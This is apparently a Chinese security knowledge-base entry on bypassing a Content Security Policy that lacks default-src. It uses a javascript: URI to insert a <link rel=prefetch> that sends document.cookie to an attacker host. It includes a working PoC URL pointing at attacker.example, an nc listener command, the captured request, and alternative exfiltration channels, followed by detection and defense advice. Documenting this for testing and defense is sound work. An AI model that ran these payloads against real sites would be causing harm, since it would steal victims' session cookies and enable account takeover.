---
id: web-generic-xss-csp-missing-default-src-link-prefetch-cookie-exfil
title: 'CSP 缺 default-src 时用 <link rel=prefetch> 外带 Cookie：在 script-src 含 unsafe-inline 下 javascript: 伪协议执行内联脚本，动态插入 rel=prefetch 指向 //attacker/?${document.cookie} 发出预加载请求'
type: scenario
domain: web
path: web/generic/xss
technique: csp-missing-default-src-link-prefetch-cookie-exfil
tags:
- xss
- csp
- csp-bypass
- link-prefetch
- prefetch
- cookie
- exfiltration
- javascript-uri
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-18'
verification:
  verified_by: V1361
  verified_at: '2026-12-18T14:07:59+08:00'
  notes: '已对照原文与截图（图 25/26 及放大裁剪）核对：CSP 头 script-src ''self'' ''unsafe-inline''; frame-src ''self'' 且 X-XSS-Protection: 0、无 default-src；javascript: 伪协议内联脚本动态插 link rel=prefetch 指向带 document.cookie 的 URL；nc 收到 GET /?flag=... 带 Purpose: prefetch、HeadlessChrome/64 UA、Accept: */*、Accept-Encoding: gzip, deflate，均与原文一致。已将 PoC 示例中的 flag 前缀写法改为 <cookie-value> 占位（KB+staging 同步）。未验证点：未在浏览器实测预加载时序。原文无受影响版本声明，未设 versions；无竞赛或题目名与来源信息。'
url: /docs/web/generic/xss/web-generic-xss-csp-missing-default-src-link-prefetch-cookie-exfil/
draft: false
kb_aliases:
- link rel=prefetch CSP bypass
- prefetch 预加载 外带 cookie
- CSP 缺 default-src 外带
- javascript 伪协议 内联脚本 CSP
- 预加载外带 XSS
- rel=prefetch cookie exfil
---

## 一句话结论

当响应头只有 `Content-Security-Policy: script-src 'self' 'unsafe-inline'; frame-src 'self'`（没有 `default-src`、`connect-src`、`img-src` 等兜底指令）时，仍可用 `javascript:` 伪协议执行内联脚本（`unsafe-inline` 允许）；脚本不直接改 `location`，而是 `document.createElement('link')` 设 `rel=prefetch`、`href='http://attacker/?${document.cookie}'` 后 `document.head.appendChild`，页面渲染完成后浏览器会向该地址发预加载请求（带 `Purpose: prefetch` 头），Cookie 随查询串到达攻击者，绕过只限制 script/frame 来源的 CSP。

## 原理

- **CSP 指令只约束对应资源类型**：给出的策略只有 `script-src` 与 `frame-src`，没有 `default-src`，未被任何指令覆盖的资源类型（如 `<link rel=prefetch>` 的预加载请求）不会被拦截——原文实测请求能发出。
- **内联执行**：`script-src 'self' 'unsafe-inline'` 允许内联脚本；原文把 `javascript:` URI 放进反射点直接执行内联 JS（payload 以 `javascript:` 开头，不用 `<script src>` 外链）。
- **prefetch 是资源提示**：`<link rel=prefetch>` 让浏览器在页面渲染/空闲时对 `href` 发起 GET 请求，URL 与查询串被带出；原文用 `nc` 监听到 `GET /?flag=... HTTP/1.1`，请求头含 `Purpose: prefetch`、`User-Agent: ...HeadlessChrome/64...`、`Accept: */*`，确认是预加载请求而非脚本/图片请求。
- **与 dns-prefetch 的差别**：`prefetch` 发出完整 HTTP 请求，直接把 `document.cookie` 放进 query；`dns-prefetch` 只能把数据编码进子域走 DNS。两者都不是 fetch/script/img 资源类型，在 CSP 指令缺省时可作侧信道。
- **原外带代码**：`var xss = document.createElement('link'); xss.setAttribute('rel','prefetch'); xss.setAttribute('href','http://attacker/?${document.cookie}'); document.head.appendChild(xss);`。

## 触发条件

- 存在 XSS/HTML 注入，且能执行内联 JS（`unsafe-inline` + `javascript:` 伪协议，或其它已成立的内联执行方式）。
- CSP 缺 `default-src`（或对应兜底指令），只列了 `script-src`/`frame-src` 等；目标浏览器对 `rel=prefetch` 不作 CSP 拦截（原文环境实测发出）。
- 受害浏览器支持 `<link rel=prefetch>`；页面渲染完成后会触发预加载。
- `document.cookie` 可读（Cookie 非 `HttpOnly`），目标可出网到攻击者地址。

## 利用步骤

1. 看响应头确认 CSP：`script-src 'self' 'unsafe-inline'; frame-src 'self'`（无 default-src），同时 `X-XSS-Protection: 0`。
2. 构造 `javascript:` payload：`javascript:var xss = document.createElement('link');xss.setAttribute('rel','prefetch');xss.setAttribute('href','http://attacker/?${document.cookie}');document.head.appendChild(xss);` 提交到反射点。
3. 页面渲染完成后浏览器对 href 发起预加载 GET；攻击者 `nc -lvvkp 1234` 收到 `GET /?flag=<cookie> HTTP/1.1`，请求头带 `Purpose: prefetch`。
4. 把示例 flag 换成真实 Cookie 内容即可读取。

## PoC

```text
# 反射点 URL（q 后的 javascript: 载荷）
http://victim.example/?q=javascript:var xss = document.createElement(`link`);xss.setAttribute(`rel`, `prefetch`);xss.setAttribute(`href`, `http://attacker.example:1234/?${document.cookie}`);document.head.appendChild(xss);

# 攻击者监听
nc -lvvkp 1234
# 收到：
GET /?flag=<cookie-value> HTTP/1.1
Host: attacker.example:1234
Connection: keep-alive
Purpose: prefetch
User-Agent: Mozilla/5.0 ... HeadlessChrome/64.0.3264.0 Safari/537.36
Accept: */*
Accept-Encoding: gzip, deflate
```

## 变体与关联

- **同为资源提示外带**：[[web-generic-xss-dns-prefetch-csp-cookie-dns-exfil]]（`<link rel=dns-prefetch>` 把数据编码进子域走 DNS）；本例是 `rel=prefetch` 走 HTTP query，无需 DNS 日志。
- **CSP 其它缺口**：[[web-generic-xss-csp-self-uploaded-js-same-origin-script]]、[[web-generic-xss-csp-navigation-location-meta-refresh-exfil]]、[[web-generic-xss-csp-img-src-star-dangling-img-exfil]]。
- **变体**：若 `rel=prefetch` 被拦可换 `rel=preconnect`/`rel=dns-prefetch`（只做连接/DNS）、`new Image().src`（若 img-src 未设）、`fetch`/`sendBeacon`（若 connect-src 未设）；CSP 写了 `default-src 'self'` 时这些多被拦住，需换别的通道。
- **边界**：预加载是否发出取决于浏览器实现与空闲时机；`javascript:` URI 的执行受 `unsafe-inline` 影响；`document.cookie` 为空或 HttpOnly 时需改读 DOM/其它数据。

## 检测与防御

- 检测：CSP 同时出现 `unsafe-inline` 且缺 `default-src`；出站流量/访问日志出现 `Purpose: prefetch` 且 URL 带 cookie/flag 特征；页面动态创建 `<link rel=prefetch>` 的脚本。
- 防御：显式写 `default-src 'self'`；`script-src` 移除 `unsafe-inline`（改用 nonce/hash）；禁止 `javascript:` 导航；给 Cookie 加 `HttpOnly`。
- 审计：评审 CSP 是否缺兜底指令，以及 `rel` 资源提示通道是否被列出/限制。
